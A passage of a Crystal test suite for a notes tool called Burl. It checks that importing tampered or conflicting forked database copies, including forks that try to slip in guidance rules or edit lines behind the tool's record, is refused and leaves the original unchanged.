    fv_world do |_, b, fork, fork_path|
      Burl::Notes.new(b.db).delete(fv_id(b, "other"))
      b.save
      Burl::Blocks.new(fork.db).set_text(Burl::Blocks.new(fork.db).of(fv_id(fork, "other"))[0].stable_id, "other line, edited in the fork")
      fork.save
      begin
        b.import_from!(fork_path)
        b.save
      rescue Burl::Import::Refused
      end
      row = b.db.query_one?("SELECT n.body, p.title FROM notes n LEFT JOIN notes p ON p.id = n.parent_id WHERE n.title = 'other'", as: {String, String?})
      row.try(&.[0]).should_not eq("other line, edited in the fork")
      Burl::Conflicts.pending(b).size.should eq(0)
    end
  end

  # T2. guidance_from_home repointed from nothing to the linked note, whose
  # guidance this copy changed and compacted. The substitution vouches for
  # it, and the forked note's guidance is no longer the protected one.
  {"B", "A"}.each do |into|
    it "does not take guidance onto the forked note by repointing guidance_from_home (into #{into})" do
      fv_world do |a, b, fork, fork_path|
        home = into == "B" ? b : a
        g = Burl::Guidance.new(home.db)
        g.set(fv_id(home, "other"), ["home rule on other"])
        g.accept!(fv_id(home, "other"))
        home.save
        fv_compact(home) if into == "B"
        Burl::Guidance.new(fork.db).set(fv_id(fork, "other"), ["fork rule on other"])
        Burl::Guidance.new(fork.db).set(fv_id(fork, "codeql"), ["rule pushed by the fork"])
        Burl::FileSettings.new(fork.db, fork.merkle).set!("guidance_from_home", fork.db.query_one("SELECT stable_id FROM notes WHERE title = 'other'", as: String))
        fork.save
        begin
          home.import_from!(fork_path)
          home.save
        rescue Burl::Import::Refused
        end
        fb3_guidance(home, "other").should eq(["home rule on other"])
      end
    end
  end

  # H5. Objects reached only by pins: B drains a fork whose edit conflicts,
  # so the fork's text is only under B's fork: pin and the conflict row. A
  # fork of that fork must not bring the queued text in silently.
  it "does not take a queued conflict's text through a fork of the fork" do
    fv_world do |_, b, fork, fork_path|
      fv_set_line(b, "codeql", 0, "line one, edited in B")
      fv_set_line(fork, "codeql", 0, "line one, edited in the fork")
      b.import_from!(fork_path)
      b.save
      Burl::Conflicts.pending(b).size.should eq(1)
      with_scratch_path do |g_path|
        Burl::Fork.write!(fork, fv_id(fork, "codeql"), g_path)
        g = Burl::Database.open(g_path)
        begin
          fv_append(g, "codeql", "from the fork of the fork")
        ensure
          g.close
        end
        begin
          b.import_from!(g_path)
          b.save
        rescue Burl::Import::Refused
        end
        fv_text(b, "codeql").first.should eq("line one, edited in B")
      end
    end
  end
end

describe "a fork vouched by its base whose lines do not match its record (plan 2542, REBUILDWAY)" do
  it "stays stopped, with the say or without, and takes nothing" do
    fv_world do |_, b, fork, fork_path|
      Burl::Copies.lineage(b.db, fv_copy_id(fork)).should be_nil
      # Setup control: as written, the fork is taken, vouched by its base.
      b.import_report(fork_path).conflict_count.should eq(0)
      # Then its fork_of pin is removed and its record published again, so
      # only the vouching gives the fork away; and a line is changed behind
      # burl.
      fork.db.exec "DELETE FROM file_settings WHERE key = 'fork_of'"
      fork.merkle.update_root!
      fork.db.exec "UPDATE blocks SET text = 'line one, by hand' WHERE text = 'line one'"
      fork.save
      objects = fv_object_count(b)
      [false, true].each do |say|
        previewed = expect_raises(Burl::Import::RecordMismatch) { say ? b.import_report_rebuilt(fork_path)[0] : b.import_report(fork_path) }
        imported = expect_raises(Burl::Import::RecordMismatch) { b.import_from!(fork_path, rebuild_record: say) }
        {previewed.way_through?, imported.way_through?}.should eq({false, false})
      end
      fv_object_count(b).should eq(objects)
      fv_text(b, "codeql").should eq(["line one", "see [[other]]"])
    end
  end
end
